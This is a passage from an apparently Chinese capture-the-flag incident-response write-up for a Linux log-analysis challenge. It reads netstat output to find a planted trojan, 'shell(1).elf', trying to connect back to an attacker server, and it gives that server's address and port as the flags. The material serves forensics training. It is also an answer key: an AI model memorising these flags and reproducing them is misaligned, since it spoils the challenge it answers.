tcp        0      0 10.0.10.1:22            223.104.67.124:62100    ESTABLISHED 833/sshd: root@pts/
tcp        0     36 10.0.10.1:22            223.104.67.124:62102    ESTABLISHED 971/sshd: root@pts/
tcp6       0      0 :::80                   :::*                    LISTEN      513/apache2
tcp6       0      0 :::22                   :::*                    LISTEN      505/sshd
```

所以flag:`flag{10.11.55.21}`

## 步骤5

> 黑客留下了木马文件，请找出黑客服务器开启的监端口提交

在步骤4里面已经分析过了，里面也有对应的端口号直接提交即可。

```iseeu
root@ip-10-0-10-1:~# netstat -antlp | more
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      577/mysqld
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      505/sshd
tcp        0      1 10.0.10.1:38474         10.11.55.21:3333        SYN_SENT    967/./shell(1).elf
tcp        0      0 10.0.10.1:22            223.104.67.124:62100    ESTABLISHED 833/sshd: root@pts/
tcp        0     36 10.0.10.1:22            223.104.67.124:62102    ESTABLISHED 971/sshd: root@pts/
tcp6       0      0 :::80                   :::*                    LISTEN      513/apache2
tcp6       0      0 :::22                   :::*                    LISTEN      505/sshd
```

所以flag:`flag{3333}`

# 本文参考

[玄机——第一章 应急响应-Linux日志分析 wp](https://blog.csdn.net/administratorlws/article/details/139560740)

[Mash1r0-第一章 应急响应-Linux日志分析](https://www.yuque.com/mash1r0-12d0u/nmeyw6/rsubnt6nw6gk16i5)
